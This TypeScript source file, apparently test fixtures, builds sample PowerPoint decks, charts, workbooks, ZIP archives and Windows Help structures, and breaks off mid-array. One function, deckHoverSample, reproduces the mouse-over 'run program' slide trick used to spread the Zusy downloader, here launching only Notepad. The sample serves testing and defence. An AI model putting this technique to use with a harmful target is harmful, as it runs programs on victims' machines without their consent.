export const deckAt = (x: number, y: number, w: number, h: number, more = '') => `<a:xfrm${more}><a:off x="${x * 12700}" y="${y * 12700}"/><a:ext cx="${w * 12700}" cy="${h * 12700}"/></a:xfrm>`;
export const deckShape = (name: string, properties: string, paragraphs = '', { ph = '', body = '<a:bodyPr/>', about = '' } = {}) =>
    `<p:sp><p:nvSpPr><p:cNvPr id="2" name="${name}">${about}</p:cNvPr><p:cNvSpPr/><p:nvPr>${ph}</p:nvPr></p:nvSpPr><p:spPr>${properties}</p:spPr>${paragraphs ? `<p:txBody>${body}<a:lstStyle/>${paragraphs}</p:txBody>` : ''}</p:sp>`;
export const deckText = (text: string, run = '', paragraph = '') => `<a:p>${paragraph}<a:r><a:rPr lang="en-US"${run ? `>${run}</a:rPr>` : '/>'}<a:t>${text}</a:t></a:r></a:p>`;

/** A presentation 720 by 405 points (16:9), its colors and styles its own. */
export function deckPackage({
    slides,
    deck = '',
    layout,
    master,
    masterBackground = '<a:solidFill><a:schemeClr val="bg1"/></a:solidFill>',
    fills,
    parts = [],
    uses = [],
    more = {},
    type = `${DECK_TYPES}presentation.main+xml`,
}: DeckSample): Uint8Array {
    const tree = (shapes: string, background = '') =>
        `<p:cSld>${background ? `<p:bg><p:bgPr>${background}<a:effectLst/></p:bgPr></p:bg>` : ''}<p:spTree><p:nvGrpSpPr><p:cNvPr id="1" name=""/><p:cNvGrpSpPr/><p:nvPr/></p:nvGrpSpPr><p:grpSpPr/>${shapes}</p:spTree></p:cSld>`;
    const map = 'bg1="lt1" tx1="dk1" bg2="lt2" tx2="dk2" accent1="accent1" accent2="accent2" accent3="accent3" accent4="accent4" accent5="accent5" accent6="accent6" hlink="hlink" folHlink="folHlink"';
    const colors = Object.entries({
        dk1: '10233C',
        lt1: 'FFFFFF',
        dk2: '1F4E79',
        lt2: 'E8F0F8',
        accent1: '1F6FB2',
        accent2: '9DF042',
        accent3: 'F2A33A',
        accent4: 'C8455A',
        accent5: '6B3D98',
        accent6: '2B9C8A',
        hlink: '1F6FB2',
        folHlink: '6B3D98',
    });
    const phClr = '<a:solidFill><a:schemeClr val="phClr"/></a:solidFill>';
    const font = '<a:latin typeface="Arial"/><a:ea typeface=""/><a:cs typeface=""/>';
    const theme = `<a:theme xmlns:a="${OOXML}/drawingml/2006/main" name="Sample"><a:themeElements><a:clrScheme name="Sample">${colors.map(([k, v]) => `<a:${k}><a:srgbClr val="${v}"/></a:${k}>`).join('')}</a:clrScheme><a:fontScheme name="Sample"><a:majorFont>${font}</a:majorFont><a:minorFont>${font}</a:minorFont></a:fontScheme><a:fmtScheme name="Sample"><a:fillStyleLst>${fills ?? phClr.repeat(3)}</a:fillStyleLst><a:lnStyleLst>${[1, 2, 3].map((w) => `<a:ln w="${w * 12700}">${phClr}</a:ln>`).join('')}</a:lnStyleLst><a:effectStyleLst>${'<a:effectStyle><a:effectLst/></a:effectStyle>'.repeat(3)}</a:effectStyleLst><a:bgFillStyleLst>${phClr.repeat(3)}</a:bgFillStyleLst></a:fmtScheme></a:themeElements></a:theme>`;
    const level = (n: number, size: number, bullet: string) =>
        `<a:lvl${n}pPr marL="${n * 285750}" indent="-285750"><a:spcBef><a:spcPts val="600"/></a:spcBef>${bullet}<a:defRPr sz="${size}"><a:solidFill><a:schemeClr val="tx1"/></a:solidFill><a:latin typeface="+mn-lt"/></a:defRPr></a:lvl${n}pPr>`;
    const styles = `<p:txStyles><p:titleStyle><a:lvl1pPr><a:defRPr sz="3200" b="1"><a:solidFill><a:schemeClr val="tx2"/></a:solidFill><a:latin typeface="+mj-lt"/></a:defRPr></a:lvl1pPr></p:titleStyle><p:bodyStyle>${level(1, 2000, '<a:buFont typeface="Arial"/><a:buChar char="•"/>')}${level(2, 1600, '<a:buFont typeface="Arial"/><a:buChar char="–"/>')}</p:bodyStyle><p:otherStyle><a:lvl1pPr><a:defRPr sz="1800"/></a:lvl1pPr></p:otherStyle></p:txStyles>`;
    const usual =
        deckShape('Title', deckAt(40, 24, 640, 56), deckText('Click to edit the title'), { ph: '<p:ph type="title"/>', body: '<a:bodyPr anchor="ctr"/>' }) +
        deckShape('Body', deckAt(40, 96, 640, 250), deckText('Click to edit the text'), { ph: '<p:ph type="body" idx="1"/>' });
    const all: Parameters<typeof officePackage>[0] = [
        {
            name: 'ppt/presentation.xml',
            type,
            data: `<p:presentation ${DECK_SPACES}><p:sldMasterIdLst><p:sldMasterId id="2147483648" r:id="rId1"/></p:sldMasterIdLst><p:sldIdLst>${slides.map((_, i) => `<p:sldId id="${256 + i}" r:id="rId${3 + uses.length + i}"/>`).join('')}</p:sldIdLst><p:sldSz cx="9144000" cy="5143500"/><p:notesSz cx="6858000" cy="9144000"/>${deck}</p:presentation>`,
        },
        { name: 'ppt/theme/theme1.xml', type: 'application/vnd.openxmlformats-officedocument.theme+xml', data: theme },
        {
            name: 'ppt/slideMasters/slideMaster1.xml',
            type: `${DECK_TYPES}slideMaster+xml`,
            data: `<p:sldMaster ${DECK_SPACES}>${tree(master ?? usual, masterBackground)}<p:clrMap ${map}/><p:sldLayoutIdLst><p:sldLayoutId id="2147483649" r:id="rId1"/></p:sldLayoutIdLst>${styles}</p:sldMaster>`,
        },
        {
            name: 'ppt/slideLayouts/slideLayout1.xml',
            type: `${DECK_TYPES}slideLayout+xml`,
            data: `<p:sldLayout ${DECK_SPACES}>${tree(layout ?? usual.replaceAll(/<a:xfrm>.*?<\/a:xfrm>/g, ''))}</p:sldLayout>`,
        },
        ...parts,
    ];
    const related: Parameters<typeof officePackage>[1] = {
        '': [{ type: 'officeDocument', target: 'ppt/presentation.xml' }],
        'ppt/presentation.xml': [
            { type: 'slideMaster', target: 'slideMasters/slideMaster1.xml' },
            { type: 'theme', target: 'theme/theme1.xml' },
            ...uses.map((u) => ({ type: u.rel, target: u.target })),
            ...slides.map((_, i) => ({ type: 'slide', target: `slides/slide${i + 1}.xml` })),
        ],
        'ppt/slideMasters/slideMaster1.xml': [
            { type: 'slideLayout', target: '../slideLayouts/slideLayout1.xml' },
            { type: 'theme', target: '../theme/theme1.xml' },
        ],
        'ppt/slideLayouts/slideLayout1.xml': [{ type: 'slideMaster', target: '../slideMasters/slideMaster1.xml' }],
        ...more,
    };
    slides.forEach((s, i) => {
        const name = `ppt/slides/slide${i + 1}.xml`;
        all.push({
            name,
            type: `${DECK_TYPES}slide+xml`,
            data: `<p:sld ${DECK_SPACES}${s.attributes ? ` ${s.attributes}` : ''}>${tree(s.shapes, s.background)}<p:clrMapOvr><a:masterClrMapping/></p:clrMapOvr>${s.after ?? ''}</p:sld>`,
        });
        related[name] = [{ type: 'slideLayout', target: '../slideLayouts/slideLayout1.xml' }, ...(s.uses ?? []).map((u) => ({ type: u.rel, target: u.target, external: u.external }))];
        if (!s.notes) return;
        related[name].push({ type: 'notesSlide', target: `../notesSlides/notesSlide${i + 1}.xml` });
        related[`ppt/notesSlides/notesSlide${i + 1}.xml`] = [{ type: 'slide', target: `../slides/slide${i + 1}.xml` }];
        all.push({
            name: `ppt/notesSlides/notesSlide${i + 1}.xml`,
            type: `${DECK_TYPES}notesSlide+xml`,
            data: `<p:notes ${DECK_SPACES}>${tree(deckShape('Notes', '', s.notes.map((t) => deckText(t)).join(''), { ph: '<p:ph type="body" idx="1"/>' }))}</p:notes>`,
        });
    });
    return officePackage(all, related);
}

// ── Charts ──────────────────────────────────────────────────────────────────────────────────────────────────────────

/** One set of a chart's values: with a copy of them, or only the cells they're in. */
export interface ChartSeries {
    name?: string;
    values?: (number | null)[];
    /** The names along the axis; numbers, for a scatter chart. */
    labels?: (string | number)[];
    format?: string;
    cells?: { name?: string; values: string; labels?: string };
    /** Elements after its name and before its values, as the schema has them. */
    more?: string;
}
const chartCache = (list: (string | number | null)[], format?: string) =>
    `${format ? `<c:formatCode>${format}</c:formatCode>` : ''}<c:ptCount val="${list.length}"/>${list.map((v, i) => (v === null ? '' : `<c:pt idx="${i}"><c:v>${v}</c:v></c:pt>`)).join('')}`;
export const chartSeries = (all: ChartSeries[], from = 0, [along, up] = ['cat', 'val']) =>
    all
        .map(({ name, values, labels, format, cells, more = '' }, i) => {
            const title = cells?.name ? `<c:tx><c:strRef><c:f>${cells.name}</c:f></c:strRef></c:tx>` : name ? `<c:tx><c:v>${name}</c:v></c:tx>` : '';
            const words = labels?.some((l) => typeof l === 'string');
            const cat = cells?.labels
                ? `<c:${along}><c:strRef><c:f>${cells.labels}</c:f></c:strRef></c:${along}>`
                : labels
                  ? `<c:${along}><c:${words ? 'strLit' : 'numLit'}>${chartCache(labels)}</c:${words ? 'strLit' : 'numLit'}></c:${along}>`
                  : '';
            const of = cells ? `<c:numRef><c:f>${cells.values}</c:f></c:numRef>` : `<c:numLit>${chartCache(values ?? [], format)}</c:numLit>`;
            return `<c:ser><c:idx val="${from + i}"/><c:order val="${from + i}"/>${title}${more}${cat}<c:${up}>${of}</c:${up}></c:ser>`;
        })
        .join('');
const CHART_SPACES = `xmlns:a="${OOXML}/drawingml/2006/main"`;
/** A chart's part: what's in its plot area, and after that. */
export const chartPart = (plots: string, { title = '', after = '', outer = '' } = {}) =>
    `<c:chartSpace xmlns:c="${OOXML}/drawingml/2006/chart" ${CHART_SPACES}><c:chart>${title ? `<c:title><c:tx><c:rich><a:bodyPr/><a:p><a:r><a:t>${title}</a:t></a:r></a:p></c:rich></c:tx><c:overlay val="0"/></c:title>` : ''}<c:autoTitleDeleted val="${title ? 0 : 1}"/><c:plotArea>${plots}</c:plotArea>${after}</c:chart>${outer}</c:chartSpace>`;
/** An axis for names and one for values, with lines across from it. */
export const chartAxes = ({ x = '', y = '', kind = 'catAx', at = ['b', 'l'], ids = [1, 2] } = {}) =>
    `<c:${kind}><c:axId val="${ids[0]}"/><c:scaling><c:orientation val="minMax"/></c:scaling><c:delete val="0"/><c:axPos val="${at[0]}"/>${x}<c:crossAx val="${ids[1]}"/></c:${kind}><c:valAx><c:axId val="${ids[1]}"/>${y.includes('<c:scaling>') ? '' : '<c:scaling><c:orientation val="minMax"/></c:scaling>'}<c:delete val="0"/><c:axPos val="${at[1]}"/><c:majorGridlines/>${y}<c:crossAx val="${ids[0]}"/></c:valAx>`;
export const chartIds = (a = 1, b = 2) => `<c:axId val="${a}"/><c:axId val="${b}"/>`;
/** One of the kinds Office 2016 added, which are written in another way. */
export const newerChartPart = (kind: string, data: string, { title = 'Chart', layout = '', axes = '', more = '' } = {}) =>
    `<cx:chartSpace xmlns:cx="http://schemas.microsoft.com/office/drawing/2014/chartex" ${CHART_SPACES}><cx:chartData><cx:data id="0">${data}</cx:data></cx:chartData><cx:chart><cx:title><cx:tx><cx:txData><cx:v>${title}</cx:v></cx:txData></cx:tx></cx:title><cx:plotArea><cx:plotAreaRegion><cx:series layoutId="${kind}"><cx:dataLabels><cx:visibility seriesName="0" categoryName="${/^(treemap|sunburst)$/.test(kind) ? 1 : 0}" value="1"/></cx:dataLabels><cx:dataId val="0"/>${layout ? `<cx:layoutPr>${layout}</cx:layoutPr>` : ''}</cx:series>${more}</cx:plotAreaRegion>${axes}</cx:plotArea></cx:chart></cx:chartSpace>`;
export const NEWER_AXES = '<cx:axis id="0"><cx:catScaling gapWidth="0.5"/><cx:tickLabels/></cx:axis><cx:axis id="1"><cx:valScaling/><cx:majorGridlines/><cx:tickLabels/></cx:axis>';
export const newerLevel = (list: (string | number)[]) => `<cx:lvl ptCount="${list.length}">${list.map((v, i) => (v === '' ? '' : `<cx:pt idx="${i}">${v}</cx:pt>`)).join('')}</cx:lvl>`;

/** What a slide or a sheet shows a chart with: `at` in points on a slide. */
const chartGraphic = (newer = false) =>
    newer
        ? '<a:graphic><a:graphicData uri="http://schemas.microsoft.com/office/drawing/2014/chartex"><cx:chart xmlns:cx="http://schemas.microsoft.com/office/drawing/2014/chartex" r:id="rId2"/></a:graphicData></a:graphic>'
        : `<a:graphic><a:graphicData uri="${OOXML}/drawingml/2006/chart"><c:chart xmlns:c="${OOXML}/drawingml/2006/chart" r:id="rId2"/></a:graphicData></a:graphic>`;
export const deckChart = (newer = false, [x, y, w, h] = [40, 90, 640, 290]) => {
    const frame = `<p:graphicFrame><p:nvGraphicFramePr><p:cNvPr id="4" name="Chart"/><p:cNvGraphicFramePr/><p:nvPr/></p:nvGraphicFramePr><p:xfrm><a:off x="${x * 12700}" y="${y * 12700}"/><a:ext cx="${w * 12700}" cy="${h * 12700}"/></p:xfrm>${chartGraphic(newer)}</p:graphicFrame>`;
    return newer ? `<mc:AlternateContent><mc:Choice xmlns:cx1="http://schemas.microsoft.com/office/drawing/2015/9/8/chartex" Requires="cx1">${frame}</mc:Choice></mc:AlternateContent>` : frame;
};
const CHART_TYPE = 'application/vnd.openxmlformats-officedocument.drawingml.chart+xml';
const NEWER_TYPE = 'application/vnd.ms-office.chartex+xml';
/** A presentation with a chart on each slide. */
export const chartDeck = (charts: { title?: string; part: string }[]) =>
    deckPackage({
        slides: charts.map(({ title, part }, i) => ({
            shapes: (title ? deckShape('Title', '', deckText(title), { ph: '<p:ph type="title"/>' }) : '') + deckChart(part.startsWith('<cx:')),
            uses: [{ rel: 'chart', target: `../charts/chart${i + 1}.xml` }],
        })),
        parts: charts.map(({ part }, i) => ({ name: `ppt/charts/chart${i + 1}.xml`, type: part.startsWith('<cx:') ? NEWER_TYPE : CHART_TYPE, data: part })),
    });

const QUARTERS = ['Spring', 'Summer', 'Fall', 'Winter'];
/** Charts of several kinds, a slide each. */
export const chartDeckSample = () =>
    chartDeck([
        {
            title: 'Columns, with a line over them',
            part: chartPart(
                `<c:barChart><c:barDir val="col"/><c:grouping val="clustered"/><c:varyColors val="0"/>${chartSeries([
                    { name: 'Kites', values: [40, 65, 52, 18], labels: QUARTERS },
                    { name: 'Balloons', values: [22, 48, 30, 25], labels: QUARTERS },
                ])}<c:gapWidth val="80"/>${chartIds()}</c:barChart><c:lineChart><c:grouping val="standard"/><c:varyColors val="0"/>${chartSeries([{ name: 'Wind', values: [0.42, 0.31, 0.55, 0.68], labels: QUARTERS, format: '0%', more: '<c:marker><c:symbol val="circle"/><c:size val="7"/></c:marker>' }], 2)}${chartIds(3, 4)}</c:lineChart>${chartAxes()}<c:catAx><c:axId val="3"/><c:scaling/><c:delete val="1"/><c:axPos val="b"/><c:crossAx val="4"/></c:catAx><c:valAx><c:axId val="4"/><c:scaling/><c:delete val="0"/><c:axPos val="r"/><c:numFmt formatCode="0%" sourceLinked="0"/><c:crossAx val="3"/><c:crosses val="max"/></c:valAx>`,
                { title: 'Sold in a year', after: '<c:legend><c:legendPos val="b"/></c:legend>' }
            ),
        },
        {
            title: 'A pie, with its labels',
            part: chartPart(
                `<c:pieChart><c:varyColors val="1"/>${chartSeries([{ name: 'Sold', values: [40, 65, 52, 18], labels: QUARTERS, more: '<c:explosion val="4"/><c:dLbls><c:showVal val="0"/><c:showCatName val="1"/><c:showPercent val="1"/></c:dLbls>' }])}<c:firstSliceAng val="30"/></c:pieChart>`
            ),
        },
        {
            title: 'Points, and the line nearest them',
            part: chartPart(
                `<c:scatterChart><c:scatterStyle val="lineMarker"/><c:varyColors val="0"/>${chartSeries([{ name: 'Measured', values: [2.1, 3.9, 6.2, 7.8, 10.1], labels: [1, 2, 3, 4, 5], more: '<c:spPr><a:ln><a:noFill/></a:ln></c:spPr><c:trendline><c:trendlineType val="linear"/></c:trendline>' }], 0, ['xVal', 'yVal'])}${chartIds()}</c:scatterChart>${chartAxes({ kind: 'valAx' })}`,
                { after: '<c:legend><c:legendPos val="r"/></c:legend>' }
            ),
        },
        {
            title: 'A waterfall (from Office 2016 on)',
            part: newerChartPart(
                'waterfall',
                `<cx:strDim type="cat">${newerLevel(['Start', 'Sales', 'Rent', 'Wages', 'End'])}</cx:strDim><cx:numDim type="val">${newerLevel([100, 60, -35, -50, 75])}</cx:numDim>`,
                { title: 'Where the money went', layout: '<cx:subtotals><cx:idx val="0"/><cx:idx val="4"/></cx:subtotals>', axes: NEWER_AXES }
            ),
        },
    ]);

/** A workbook with a chart that has no copy of its values: only the cells they're in, and a treemap by its names. */
export function chartBook(part: string, sheetData: string, { newer = part.startsWith('<cx:'), book = '' } = {}): Uint8Array {
    const drawing = `<xdr:wsDr xmlns:xdr="${OOXML}/drawingml/2006/spreadsheetDrawing" xmlns:a="${OOXML}/drawingml/2006/main"><xdr:oneCellAnchor><xdr:from><xdr:col>3</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>1</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:from><xdr:ext cx="4572000" cy="2743200"/><xdr:graphicFrame macro=""><xdr:nvGraphicFramePr><xdr:cNvPr id="2" name="Chart 1"/><xdr:cNvGraphicFramePr/></xdr:nvGraphicFramePr><xdr:xfrm><a:off x="0" y="0"/><a:ext cx="0" cy="0"/></xdr:xfrm>${chartGraphic(newer).replace('rId2', 'rId1')}</xdr:graphicFrame><xdr:clientData/></xdr:oneCellAnchor></xdr:wsDr>`;
    return excelPackage({
        sheets: [{ name: 'Data', body: `<sheetData>${sheetData}</sheetData><drawing r:id="rId1"/>`, uses: [{ type: 'drawing', target: '../drawings/drawing1.xml' }] }],
        book,
        others: [
            { name: 'drawings/drawing1.xml', type: 'application/vnd.openxmlformats-officedocument.drawing+xml', data: drawing, uses: [{ type: 'chart', target: '../charts/chart1.xml' }] },
            { name: 'charts/chart1.xml', type: newer ? NEWER_TYPE : CHART_TYPE, data: part },
        ],
    });
}
/** Rows of cells from A1 on, as text and numbers. */
export const cellRows = (rows: (string | number)[][]) =>
    rows
        .map(
            (row, r) =>
                `<row r="${r + 1}">${row.map((v, c) => (v === '' ? '' : `<c r="${String.fromCharCode(65 + c)}${r + 1}"${typeof v === 'string' ? ` t="inlineStr"><is><t>${v}</t></is>` : `><v>${v}</v>`}</c>`)).join('')}</row>`
        )
        .join('');
export const chartBookSample = () =>
    chartBook(
        chartPart(
            `<c:areaChart><c:grouping val="stacked"/><c:varyColors val="0"/>${chartSeries([{ cells: { name: 'Data!$B$1', values: 'Data!$B$2:$B$5', labels: 'Data!$A$2:$A$5' } }, { cells: { name: 'Data!$C$1', values: 'Data!$C$2:$C$5', labels: 'Data!$A$2:$A$5' } }])}${chartIds()}</c:areaChart>${chartAxes()}`,
            { title: 'Sold in a year', after: '<c:legend><c:legendPos val="r"/></c:legend>' }
        ),
        cellRows([['', 'Kites', 'Balloons'], ...QUARTERS.map((q, i) => [q, [40, 65, 52, 18][i], [22, 48, 30, 25][i]])])
    );

/** A presentation with what slides are made of: text in lists, shapes, a table, a picture, notes, a comment, links, a hidden slide. */
export function deckSample(): Uint8Array {
    const title = (text: string) => deckShape('Title', '', deckText(text), { ph: '<p:ph type="title"/>' });
    const fill = (color: string, inside = '') => `<a:solidFill><a:schemeClr val="${color}">${inside}</a:schemeClr></a:solidFill>`;
    const preset = (name: string, adjust = '') => `<a:prstGeom prst="${name}"><a:avLst>${adjust}</a:avLst></a:prstGeom>`;
    const cell = (text: string, more = '') => `<a:tc${more}><a:txBody><a:bodyPr/><a:lstStyle/>${deckText(text)}</a:txBody><a:tcPr anchor="ctr"/></a:tc>`;
    const row = (...cells: string[]) => `<a:tr h="381000">${cells.join('')}</a:tr>`;
    const table = `<p:graphicFrame><p:nvGraphicFramePr><p:cNvPr id="4" name="Table"/><p:cNvGraphicFramePr/><p:nvPr/></p:nvGraphicFramePr><p:xfrm><a:off x="508000" y="3302000"/><a:ext cx="4572000" cy="1143000"/></p:xfrm><a:graphic><a:graphicData uri="${OOXML}/drawingml/2006/table"><a:tbl><a:tblPr firstRow="1" bandRow="1"><a:tableStyleId>{5C22544A-7EE6-4342-B048-85BDC9FD1C3A}</a:tableStyleId></a:tblPr><a:tblGrid>${'<a:gridCol w="1524000"/>'.repeat(3)}</a:tblGrid>${row(cell('Shape'), cell('Corners'), cell('Sides'))}${row(cell('Triangle'), cell('3'), cell('3'))}${row(cell('Both agree, for every polygon', ' gridSpan="3"'), '<a:tc hMerge="1"><a:txBody><a:bodyPr/><a:p/></a:txBody></a:tc>'.repeat(2))}</a:tbl></a:graphicData></a:graphic></p:graphicFrame>`;
    const line = `<p:cxnSp><p:nvCxnSpPr><p:cNvPr id="9" name="Arrow"/><p:cNvCxnSpPr/><p:nvPr/></p:nvCxnSpPr><p:spPr>${deckAt(200, 160, 70, 0)}${preset('straightConnector1')}<a:ln w="28575">${fill('accent4')}<a:tailEnd type="triangle"/></a:ln></p:spPr></p:cxnSp>`;
    const group = `<p:grpSp><p:nvGrpSpPr><p:cNvPr id="6" name="Group"/><p:cNvGrpSpPr/><p:nvPr/></p:nvGrpSpPr><p:grpSpPr><a:xfrm><a:off x="${290 * 12700}" y="${110 * 12700}"/><a:ext cx="${200 * 12700}" cy="${100 * 12700}"/><a:chOff x="0" y="0"/><a:chExt cx="400" cy="200"/></a:xfrm></p:grpSpPr>${[
        ['star5', 0, 'accent3'],
        ['heart', 200, 'accent4'],
    ]
        .map(
            ([shape, x, color]) =>
                `<p:sp><p:nvSpPr><p:cNvPr id="7" name="${shape}"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:spPr><a:xfrm><a:off x="${x}" y="0"/><a:ext cx="200" cy="200"/></a:xfrm>${preset(String(shape))}${fill(String(color))}</p:spPr></p:sp>`
        )
        .join('')}</p:grpSp>`;
    const picture = `<p:pic><p:nvPicPr><p:cNvPr id="8" name="Picture" descr="Colors blending"/><p:cNvPicPr/><p:nvPr/></p:nvPicPr><p:blipFill><a:blip r:embed="rId2"/><a:stretch><a:fillRect/></a:stretch></p:blipFill><p:spPr>${deckAt(520, 100, 150, 150, ' rot="600000"')}${preset('ellipse')}<a:ln w="38100">${fill('accent1')}</a:ln></p:spPr></p:pic>`;
    return deckPackage({
        deck: `<p:extLst><p:ext uri="{521415D9-36F7-43E2-AB2F-B90AF26B5E84}"><p14:sectionLst><p14:section name="Shapes" id="{00000000-0000-4000-8000-000000000001}"><p14:sldIdLst><p14:sldId id="256"/><p14:sldId id="257"/></p14:sldIdLst></p14:section><p14:section name="Spare" id="{00000000-0000-4000-8000-000000000002}"><p14:sldIdLst><p14:sldId id="258"/></p14:sldIdLst></p14:section></p14:sectionLst></p:ext></p:extLst>`,
        masterBackground:
            '<a:gradFill><a:gsLst><a:gs pos="0"><a:schemeClr val="bg1"/></a:gs><a:gs pos="100000"><a:schemeClr val="bg2"/></a:gs></a:gsLst><a:lin ang="5400000" scaled="0"/></a:gradFill>',
        slides: [
            {
                shapes:
                    title('How a slide is made') +
                    deckShape(
                        'Body',
                        '',
                        deckText('A slide is a list of shapes, each drawn over the one before') +
                            deckText('Its text can be in lists inside lists', '', '<a:pPr lvl="1"/>') +
                            deckText('First', '', '<a:pPr><a:buFont typeface="+mj-lt"/><a:buAutoNum type="arabicPeriod"/></a:pPr>') +
                            deckText('Second', '', '<a:pPr><a:buFont typeface="+mj-lt"/><a:buAutoNum type="arabicPeriod"/></a:pPr>') +
                            `<a:p><a:r><a:rPr lang="en-US"/><a:t>What it doesn’t say comes from </a:t></a:r><a:r><a:rPr lang="en-US" b="1"><a:solidFill><a:schemeClr val="accent4"/></a:solidFill></a:rPr><a:t>its layout</a:t></a:r><a:r><a:rPr lang="en-US"/><a:t>, as </a:t></a:r><a:r><a:rPr lang="en-US"><a:hlinkClick r:id="rId2" tooltip="An example"/></a:rPr><a:t>the standard says</a:t></a:r></a:p>`,
                        { ph: '<p:ph idx="1"/>' }
                    ),
                uses: [{ rel: 'hyperlink', target: 'https://example.com/slides', external: true }],
                notes: ['Say hello.', 'Then ask who has seen inside one before.'],
            },
            {
                shapes:
                    title('Shapes, a table and a picture') +
                    deckShape(
                        'Rounded',
                        `${deckAt(40, 110, 150, 100)}${preset('roundRect', '<a:gd name="adj" fmla="val 25000"/>')}${fill('accent1')}`,
                        deckText('Go on', `${fill('bg1')}`, '<a:pPr algn="ctr"/>'),
                        {
                            body: '<a:bodyPr anchor="ctr"/>',
                            about: '<a:hlinkClick r:id="" action="ppaction://hlinkshowjump?jump=nextslide"/>',
                        }
                    ) +
                    line +
                    group +
                    picture +
                    table,
                uses: [
                    { rel: 'image', target: '../media/image1.png' },
                    { rel: 'comments', target: '../comments/comment1.xml' },
                ],
            },
            {
                attributes: 'show="0"',
                shapes: title('Kept back') + deckShape('Body', '', deckText('The show passes over this one.'), { ph: '<p:ph idx="1"/>' }),
            },
        ],
        uses: [{ rel: 'commentAuthors', target: 'commentAuthors.xml' }],
        parts: [
            { name: 'ppt/media/image1.png', data: png(64, 64, (x, y) => [x * 4, y * 4, 255 - (x + y) * 2]) },
            {
                name: 'ppt/commentAuthors.xml',
                type: `${DECK_TYPES}commentAuthors+xml`,
                data: `<p:cmAuthorLst ${DECK_SPACES}><p:cmAuthor id="0" name="Chimera" initials="C" lastIdx="1" clrIdx="0"/></p:cmAuthorLst>`,
            },
            {
                name: 'ppt/comments/comment1.xml',
                type: `${DECK_TYPES}comments+xml`,
                data: `<p:cmLst ${DECK_SPACES}><p:cm authorId="0" dt="2026-12-30T09:30:00.000" idx="1"><p:pos x="10" y="10"/><p:text>Is a circle a polygon?</p:text></p:cm></p:cmLst>`,
            },
        ],
    });
}

/** A show that starts a program when the mouse only passes over its text, as the ones that spread the Zusy downloader did. This one starts nothing worse than Notepad. */
export function deckHoverSample(): Uint8Array {
    return deckPackage({
        type: `${DECK_TYPES}slideshow.main+xml`,
        slides: [
            {
                shapes: deckShape('Title', '', deckText('Loading… please wait', '<a:hlinkMouseOver r:id="rId2" action="ppaction://program"/>'), { ph: '<p:ph type="title"/>' }),
                uses: [{ rel: 'hyperlink', target: 'notepad.exe', external: true }],
            },
        ],
    });
}

/** A ZIP with the extra fields programs write: Info-ZIP's times and owners on Unix, Windows' times, a name in UTF-8, Android's alignment; and a symbolic link. */
export function zipExtrasSample(): Uint8Array {
    // 1997-04-23 14:02:10 UTC, in seconds from 1970 and in 100-nanosecond steps from 1601.
    const seconds = Date.UTC(1997, 3, 23, 14, 2, 10) / 1000;
    const steps = BigInt(seconds + 11644473600) * 10000000n;
    const filetime = [...u32(Number(steps & 0xffffffffn)), ...u32(Number(steps >> 32n))];
    const owner = zipExtra(0x7875, 1, 4, ...u32(1000), 4, ...u32(1000));
    const cafe = 'Café.txt';
    // The name for programs that don't know the extra field, whose checksum is of it.
    const plain = 'Caf_.txt';
    const files: ZipFile[] = [
        {
            name: 'unix.txt',
            data: Uint8Array.from(text('Its times and owner are in extra fields.\n')),
            mode: 0o100644,
            extra: [...zipExtra(0x5455, 3, ...u32(seconds), ...u32(seconds + 60)), ...owner],
            directoryExtra: [...zipExtra(0x5455, 3, ...u32(seconds)), ...owner],
        },
        { name: 'link', data: Uint8Array.from(text('unix.txt')), mode: 0o120777 },
        {
            name: 'windows.txt',
            data: Uint8Array.from(text('Its times are as Windows keeps them.\r\n')),
            directoryExtra: zipExtra(0x000a, ...u32(0), ...u16(1), ...u16(24), ...filetime, ...filetime, ...filetime),
        },
        { name: plain, data: Uint8Array.from(text('Its name is in UTF-8 too.\n')) },
    ];
    const utf8 = zipExtra(0x7075, 1, ...u32(crc32(Uint8Array.from(text(plain)))), ...new TextEncoder().encode(cafe));
    Object.assign(files[3], { extra: utf8, directoryExtra: utf8 });
    // Zeros after the alignment, so that the data starts at a multiple of 4.
    const before = zipArchive(files);
    const at = new DataView(before.buffer).getUint32(before.length - 6, true) + 30 + 'aligned.bin'.length + 6;
    files.push({ name: 'aligned.bin', data: Uint8Array.from([1, 2, 3, 4]), extra: zipExtra(0xd935, 4, 0, ...new Array((4 - (at % 4)) % 4).fill(0)) });
    return zipArchive(files);
}

/** LZ77 as Windows Help packs it, with every byte as it is: a flag byte of 0 before each 8. */
function helpLz77(data: number[]): number[] {
    const out: number[] = [];
    for (let i = 0; i < data.length; i += 8) out.push(0, ...data.slice(i, i + 8));
    return out;
}

/** A Windows Help B+ tree of one leaf page: its header, then the page, its entries, the rest unused. */
export function helpBtree(structure: string, entries: number[][], directory = false): number[] {
    const PAGE = 1024;
    const used = entries.reduce((n, e) => n + e.length, 0);
    const name = [...text(structure), ...new Array(16 - structure.length).fill(0)];
    const header = [...u16(0x293b), ...u16(directory ? 0x0402 : 0x0002), ...u16(PAGE), ...name, ...u16(0), ...u16(0), ...u16(0), ...u16(0xffff), ...u16(1), ...u16(1), ...u32(entries.length)];
    const page = [...u16(PAGE - 8 - used), ...u16(entries.length), ...u16(0xffff), ...u16(0xffff), ...entries.flat()];
    return [...header, ...page, ...new Array(PAGE - page.length).fill(0)];
}

/** A compressed number of Windows Help: a word as a byte (value × 2) or two (× 2 + 1); a long as two bytes or four. */
const helpWord = (v: number) => (v < 128 ? [v * 2] : u16(v * 2 + 1));
const helpLong = (v: number) => (v < 32768 ? u16(v * 2) : u32(v * 2 + 1));
/** A signed one, as a record's sizes are: 0x4000 added in the short form (0x40000000 in the long). */
const helpSignedLong = (v: number) => (v + 0x4000 < 32768 ? u16((v + 0x4000) * 2) : u32((v + 0x40000000) * 2 + 1));

/** Text in Windows' character set, where ’ is 0x92; the same ending in 0; and the same with 0s after it up to `n` bytes. */
const helpText = (s: string) => [...s].map((c) => (c === '’' ? 0x92 : c.charCodeAt(0)));
export const helpString = (s: string) => [...helpText(s), 0];
const helpFixed = (s: string, n: number) => [...helpText(s), ...new Array(n - s.length).fill(0)];

/** |FONT: two faces of 20 bytes, then two fonts: MS Sans Serif, 10 points, in the window's color (1, 1, 0); Arial, 12 points, bold and green. */
const HELP_FONTS = [
    ...u16(2),
    ...u16(2),
    ...u16(8),
    ...u16(48),
    ...helpFixed('MS Sans Serif', 20),
    ...helpFixed('Arial', 20),
    ...[0, 20, 3, ...u16(0), 1, 1, 0, 1, 1, 0],
